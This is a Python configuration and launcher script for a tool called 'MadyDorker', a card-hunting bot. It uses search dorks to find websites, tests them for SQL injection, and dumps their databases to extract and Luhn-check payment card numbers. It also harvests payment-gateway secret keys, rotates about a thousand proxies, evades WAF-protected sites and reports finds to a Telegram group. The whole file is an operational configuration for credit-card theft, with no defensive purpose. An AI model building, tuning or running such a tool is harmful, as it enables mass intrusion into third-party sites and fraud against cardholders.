#!/usr/bin/env python3
"""
MadyDorker — CARD HUNTER BOT
Finds actual card numbers via SQLi injection → database dumping → Luhn validation.
Uses ~1000 proxies (4 premium inline + 996 from proxies.csv) for massive concurrency.
"""

import os
from config_v3 import DorkerConfig
from main_v3 import main

def build_card_config() -> DorkerConfig:
    """Create a card-hunting config: SQLi + dumping pipeline enabled."""
    config = DorkerConfig()

    # ── Bot identity ──
    config.telegram_bot_token = os.getenv(
        "CARD_BOT_TOKEN", ""
    )
    config.telegram_chat_id = os.getenv("DORKER_CHAT_ID", "-1003720958643")
    config.telegram_group_id = os.getenv("DORKER_GROUP_ID", "-1003720958643")

    # ── Separate database ──
    config.sqlite_db_path = os.path.join(os.path.dirname(__file__), "dorker_cards.db")

    # ═══════════════════════════════════════════════════════════
    # ENABLE SQLi + DUMPING — this is how we find actual cards
    # Pipeline: crawl → find params → test SQLi → dump DB → extract cards
    # ═══════════════════════════════════════════════════════════
    config.sqli_enabled = True              # Detect SQL injection points
    config.dumper_enabled = True            # Auto-dump via DIOS/error-based
    config.dumper_blind_enabled = True      # Enabled — capped by blind_dump_timeout (90s)
    config.blind_dump_timeout = 90            # 90s hard cap per blind dump (schema + top rows)
    config.dumper_blind_max_rows = 10         # Only first 10 rows per table (blind is slow)
    config.dumper_blind_max_tables = 5        # Only top 5 tables
    config.union_dump_enabled = True        # Union-based column extraction
    config.auto_dump_nosql = True           # NoSQL injection dumps too
    config.deep_crawl_sqli_limit = 10       # Test up to 10 crawl URLs in parallel (more aggressive)

    # ═══════════════════════════════════════════════════════════
    # DISABLE everything that doesn't find cards
    # ═══════════════════════════════════════════════════════════
    config.port_scan_enabled = False        # Not relevant to card finding
    config.oob_sqli_enabled = False         # Too slow, low yield
    config.xss_enabled = False
    config.ssti_enabled = False
    config.nosql_enabled = False            # Keep auto_dump_nosql but skip detection-only
    config.lfi_enabled = False
    config.ssrf_enabled = False
    config.cors_enabled = False
    config.redirect_enabled = False
    config.crlf_enabled = False

    # ── Disable recon that doesn't help find cards ──
    config.subdomain_enum_enabled = False
    config.api_bruteforce_enabled = False
    config.dir_fuzz_enabled = False
    config.js_analysis_enabled = False
    config.flaresolverr_fallback = False

    # ── Disable gateway/cookie noise — user doesn't want these ──
    config.cookie_hunter_enabled = False    # B3/gateway cookies = noise
    config.cookie_extraction_enabled = False # Session cookies = noise
    config.ecom_checker_enabled = False     # Ecom platform detection = noise
    config.key_validation_enabled = True    # Needed for /checkkey manual validation
    config.secret_extraction_enabled = True  # v8.0: Re-enabled — a Stripe SK found here gives
                                              # access to ALL customer cards via API. Gateway keys
                                              # on card-hunting sites are extremely high-value.

    # ── Keep useful features ──
    config.deep_crawl_enabled = True        # Crawl to find param URLs for SQLi
    config.waf_detection_enabled = True     # Skip heavily protected sites
    config.ml_filter_enabled = True         # Filter junk URLs
    config.mady_bot_feed = True
    config.fast_precheck = True             # HEAD check — skip dead sites fast
    config.precheck_timeout = 5              # 5s precheck (was hardcoded 2s — slow PHP needs more)
    config.cards_only_reporting = True      # ONLY report dumps with actual cards

    # ═══════════════════════════════════════════════════════════
    # DORKS — SQLi-focused priority dorks served FIRST every cycle
    # Regular 3.5M custom dorks fill remaining capacity
    # ═══════════════════════════════════════════════════════════
    config.priority_dork_file = os.path.join(
        os.path.dirname(__file__), "params", "sqli_universal_dorks.txt"
    )
    config.extra_priority_dork_files = [
        os.path.join(os.path.dirname(__file__), "params", "sqli_card_dorks.txt"),
        os.path.join(os.path.dirname(__file__), "params", "gateway_priority_dorks.txt"),
    ]

    # ═══════════════════════════════════════════════════════════
    # PROXY POOL — Load from env vars or CSV files
    # Set CARD_PROXY_URLS as comma-separated list in .env
    # ═══════════════════════════════════════════════════════════
    _proxy_env = os.getenv("CARD_PROXY_URLS", "")
    config.proxy_urls = [p.strip() for p in _proxy_env.split(",") if p.strip()] if _proxy_env else []
    config.proxy_url = ""  # Disable single env-var proxy
    # Also load public proxies from CSV
    config.proxy_files = [os.path.join(os.path.dirname(__file__), "proxies.csv")]

    # ═══════════════════════════════════════════════════════════
    # TIMEOUTS — SQLi testing needs more time than simple crawl
    # ═══════════════════════════════════════════════════════════
    config.url_process_timeout = 180        # 3min — SQLi detect (~10s) + enum (~10s) + dump (~60s) + crawl (~5s) = ~85s
    config.validation_timeout = 3           # Initial HTTP check
    config.ecom_probe_timeout = 2
    config.deep_crawl_timeout = 3           # Per crawl page fetch

    # ═══════════════════════════════════════════════════════════
    # PER-URL WORK — crawl harder since 95%+ URLs get filtered
    # Every surviving URL is precious — mine it for more endpoints
    # ═══════════════════════════════════════════════════════════
    config.deep_crawl_max_pages = 10        # Crawl up to 10 pages per domain (was 2)
    config.deep_crawl_max_depth = 2         # 2 levels deep — find nested param pages
    config.deep_crawl_concurrent = 150
    config.deep_crawl_delay = 0.0
    config.secret_max_concurrent = 500
    # Skip deep crawl entirely if the URL already has query params (saves ~5s per URL)
    config.skip_crawl_if_has_params = True
    # Test up to 10 crawl-discovered param URLs for SQLi (was 5)
    config.deep_crawl_sqli_limit = 10

    # ═══════════════════════════════════════════════════════════
    # MASSIVE PARALLELISM — ~1000 proxies, 16 cores, 30GB RAM
    # ═══════════════════════════════════════════════════════════
    config.concurrent_url_limit = 1500      # 16 cores × 30GB can handle massive concurrency
    config.max_concurrent_validations = 1500
    config.sqli_max_concurrent = 300        # 300 concurrent SQLi tests (was 150)
    config.waf_max_concurrent = 500         # Fast WAF detection in parallel
    config.dork_batch_size = 250            # 250 dorks searched in parallel per batch (was 100)

    # ═══════════════════════════════════════════════════════════
    # CYCLING — burn through dorks, maximize URL throughput
    # ═══════════════════════════════════════════════════════════
    config.search_delay_min = 0.01
    config.search_delay_max = 0.1
    config.cycle_delay = 1
    config.dorks_per_cycle = 5000
    config.cycle_max_urls = 50000           # Process 50K URLs per cycle
    config.cycle_max_time = 3600
    config.results_per_dork = 100

    # ═══════════════════════════════════════════════════════════
    # DOMAIN MANAGEMENT
    # ═══════════════════════════════════════════════════════════
    config.domain_revisit_hours = 0.1        # 6min cooldown (was 6hr — way too long)
    config.circuit_breaker_threshold = 10   # 10 fails before block (SQLi sites can be flaky)
    config.circuit_breaker_timeout = 1800   # 30min cooldown (was 1hr)
    config.min_content_length = 200         # Accept smaller pages with params

    # ═══════════════════════════════════════════════════════════
    # REPORTER — reduce blocking delay
    # ═══════════════════════════════════════════════════════════
    config.reporter_rate_limit = 0.05        # 50ms between messages (was 250ms)

    # ═══════════════════════════════════════════════════════════
    # SKIP DOMAINS — extended list now lives in config_v3.py (v6.1)
    # Both bots inherit the same comprehensive skip list.
    # Add cards-specific extras here if needed.
    # ═══════════════════════════════════════════════════════════

    # ═══════════════════════════════════════════════════════════
    # URL PATH FILTERING — skip non-injectable URL patterns
    # ═══════════════════════════════════════════════════════════
    config.skip_url_path_patterns = [
        "/blog/", "/article/", "/articles/", "/news/", "/press-release",
        "/wiki/", "/help/", "/support/", "/faq/", "/about/", "/about-us",
        "/terms", "/privacy", "/legal/", "/policy/", "/cookie-policy",
        "/careers/", "/jobs/", "/hiring", "/job-posting",
        "/research/", "/whitepaper", "/case-study", "/case-studies",
        "/investor", "/annual-report", "/sustainability",
        "/tutorial", "/how-to/", "/guide/", "/learn/", "/course/",
        "/documentation/", "/docs/api", "/api-reference",
        "/forum/", "/community/", "/discussion",
        "/podcast/", "/video/", "/webinar", "/event/",
        "/press/", "/media/", "/newsroom",
        ".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx",
        "/seller-handbook", "/art/", "/gallery/",
        "/science/article", "/abstract/", "/pubmed/",
        "/slide/", "/presentation/",
        "/recipe/", "/recipes/", "/calculator/", "/calculate",
        "/math/", "/finance/simple-interest", "/interest-calculator",
        "/coloring-pages", "/printable", "/crafts/",
        "/pin/", "/review/", "/reviews/",
        "/weather/", "/horoscope/", "/sitemap",
    ]

    # ── Separate storage files ──
    config.found_sites_file = os.path.join(os.path.dirname(__file__), "found_sites_cards.json")
    config.seen_domains_file = os.path.join(os.path.dirname(__file__), "seen_domains_cards.txt")
    config.vulnerable_urls_file = os.path.join(os.path.dirname(__file__), "vulnerable_urls_cards.json")
    config.gateway_keys_file = os.path.join(os.path.dirname(__file__), "gateway_keys_cards.json")

    return config


if __name__ == "__main__":
    main(build_card_config())
